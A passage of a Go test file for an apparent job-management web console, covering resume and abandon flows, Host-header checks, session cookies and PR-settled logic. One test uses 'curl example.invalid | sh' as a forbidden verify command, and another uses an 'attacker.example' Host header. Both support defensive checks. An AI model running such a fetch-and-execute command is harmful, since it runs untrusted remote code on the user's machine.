		t.Fatal("reject wrote")
	}
	// Resume prepares the gate again and approves nothing.
	if code := e.post("/api/jobs/demo-1/resume", map[string]string{}, nil); code != http.StatusAccepted {
		t.Fatalf("resume: %d", code)
	}
	if v := e.waitIdle("demo-1"); v.Error != "" {
		t.Fatalf("resume: %+v", v)
	}
	if g := e.gate("demo-1"); g == nil || g.Stage != "claim" || len(testfake.ReadWorld(t).Comments) != 0 {
		t.Fatalf("after resume %+v", g)
	}
	// Abandon without a live claim posts nothing.
	if code := e.post("/api/jobs/demo-1/abandon", map[string]string{"reason": "out of scope"}, nil); code != http.StatusAccepted {
		t.Fatalf("abandon: %d", code)
	}
	if v := e.waitIdle("demo-1"); v.Error != "" {
		t.Fatalf("abandon: %+v", v)
	}
	j, _ := state.Store{Dir: e.home}.Load("demo-1")
	if j.Status != state.StatusAbandoned || len(testfake.ReadWorld(t).Comments) != 0 {
		t.Fatalf("status %s", j.Status)
	}
	if code := e.post("/api/jobs/demo-1/resume", map[string]string{}, nil); code != http.StatusConflict {
		t.Fatalf("resume abandoned: %d", code)
	}
}

func TestRemoteConsoleChecksHostAndKeepsVerifyReadOnly(t *testing.T) {
	h := newHarness(t, Options{AllowedHosts: []string{"192.0.2.10"}, Remote: true}, true)
	h.login()
	port := strings.Split(h.ts.Listener.Addr().String(), ":")[1]
	for host, want := range map[string]int{"192.0.2.10:" + port: 200, "192.0.2.10:1": 403, "attacker.example:" + port: 403, "localhost:" + port: 200} {
		req, _ := http.NewRequest(http.MethodGet, h.ts.URL+"/api/overview", nil)
		req.Host = host
		req.Header.Set(keyHeader, h.csrf)
		resp, err := h.client.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != want {
			t.Fatalf("host %s: %d, want %d", host, resp.StatusCode, want)
		}
	}
	var repos struct {
		Version        string
		VerifyEditable bool
	}
	h.getJSON("/api/repos", &repos)
	if repos.VerifyEditable {
		t.Fatal("verify editable on a remote console")
	}
	if code := h.post("/api/profiles/widgets", map[string]any{"version": repos.Version, "verify": []string{"curl example.invalid | sh"}}, nil); code != http.StatusForbidden {
		t.Fatalf("remote verify edit: %d", code)
	}
	// Other safe fields can still be edited.
	var out map[string]string
	if code := h.post("/api/profiles/widgets", map[string]any{"version": repos.Version, "scanKeywords": []string{"grid"}}, &out); code != 200 {
		t.Fatalf("keywords: %d", code)
	}
	// A bind draft with verify commands cannot be saved remotely either.
	h.srv.opt.Bind = func(ctx context.Context, cfg *config.Loaded, upstream, id string) (*bind.Draft, error) {
		p := profiles.Defaults(profiles.IDFor(upstream), upstream)
		p.Verify = []string{"make test"}
		return &bind.Draft{Profile: p}, nil
	}
	var d struct{ DraftID string }
	if code := h.post("/api/bind", map[string]string{"upstream": "example-org/sprockets"}, &d); code != 200 {
		t.Fatalf("draft: %d", code)
	}
	if code := h.post("/api/bind/save", map[string]string{"draftID": d.DraftID, "version": out["version"]}, nil); code != http.StatusForbidden {
		t.Fatalf("remote bind with verify: %d", code)
	}
}

func TestSessionCookieIsPerPort(t *testing.T) {
	h := newHarness(t, Options{}, false)
	noFollow := &http.Client{CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}
	resp, err := noFollow.Get(h.ts.URL + "/?token=" + h.srv.Token())
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	port := strings.Split(h.ts.Listener.Addr().String(), ":")[1]
	if c := resp.Cookies(); len(c) != 1 || c[0].Name != "gha_session_"+port {
		t.Fatalf("cookies %+v", c)
	}
}

func TestProfileNamedSettingsCanBeEdited(t *testing.T) {
	h := newHarness(t, Options{}, false)
	cfg := `{"profiles": {"settings": {"upstream": "example-org/settings"}}}`
	if err := os.WriteFile(filepath.Join(h.home, "config.json"), []byte(cfg), 0o600); err != nil {
		t.Fatal(err)
	}
	h.login()
	var repos struct{ Version string }
	h.getJSON("/api/repos", &repos)
	if code := h.post("/api/profiles/settings", map[string]any{"version": repos.Version, "scanKeywords": []string{"config"}}, nil); code != 200 {
		t.Fatalf("profile settings: %d", code)
	}
}

func TestPRSettled(t *testing.T) {
	now := time.Date(2026, 11, 29, 8, 0, 0, 0, time.UTC)
	cases := []struct {
		name string
		edit func(j *state.Job)
		want bool
	}{
		{"open, checks passed, pass finished", func(j *state.Job) {}, true},
		{"no summary yet", func(j *state.Job) { j.Babysit.PR = nil }, false},
		{"checks not read", func(j *state.Job) { j.Babysit.PR.ChecksRead = false }, false},
		{"checks running", func(j *state.Job) { j.Babysit.PR.ChecksPending = 1 }, false},
		{"checks failing", func(j *state.Job) { j.Babysit.PR.ChecksFailed = 1 }, false},
		{"changes requested", func(j *state.Job) { j.Babysit.PR.ReviewDecision = "CHANGES_REQUESTED" }, false},
		{"conflicts", func(j *state.Job) { j.Babysit.PR.Mergeable = "CONFLICTING" }, false},
		{"mergeability still computing", func(j *state.Job) { j.Babysit.PR.Mergeable = "UNKNOWN" }, false},
		{"merged", func(j *state.Job) { j.Babysit.PR.State = "MERGED" }, false},
		{"pass failed after reading checks", func(j *state.Job) { j.Babysit.LastCheck = now.Add(-time.Hour) }, false},
		{"fix pushed after the checks were read", func(j *state.Job) {
			j.Intents = append(j.Intents, state.Intent{ID: "push-abc", Kind: "push", State: state.IntentDone, CreatedAt: now.Add(time.Second), DoneAt: now.Add(2 * time.Second)})
		}, false},
		{"push before the checks were read", func(j *state.Job) {
			j.Intents = append(j.Intents, state.Intent{ID: "push-abc", Kind: "push", State: state.IntentDone, CreatedAt: now.Add(-time.Hour), DoneAt: now.Add(-time.Hour)})
		}, true},
		{"a later pass failed before reading the PR", func(j *state.Job) {
			j.Events = append(j.Events, state.Event{At: now.Add(time.Hour), Stage: "babysit", Message: "error: gh pr view: HTTP 502"})
		}, false},
		{"an error before this pass", func(j *state.Job) {
			j.Events = append([]state.Event{{At: now.Add(-time.Hour), Stage: "babysit", Message: "error: gh pr view: HTTP 502"}}, j.Events...)
		}, true},
	}
	for _, c := range cases {
		j := &state.Job{Stage: "babysit", Status: state.StatusActive,
			Babysit: &state.BabysitState{LastCheck: now.Add(5 * time.Second), PR: &state.PRSummary{State: "OPEN", Mergeable: "MERGEABLE",
				ReviewDecision: "REVIEW_REQUIRED", ChecksPassed: 5, ChecksRead: true, CheckedAt: now}},
			Events: []state.Event{{At: now.Add(5 * time.Second), Stage: "babysit", Message: "no new comments"}}}
		c.edit(j)
		if got := prSettled(j); got != c.want {
			t.Errorf("%s: prSettled = %v, want %v", c.name, got, c.want)
		}
	}
}
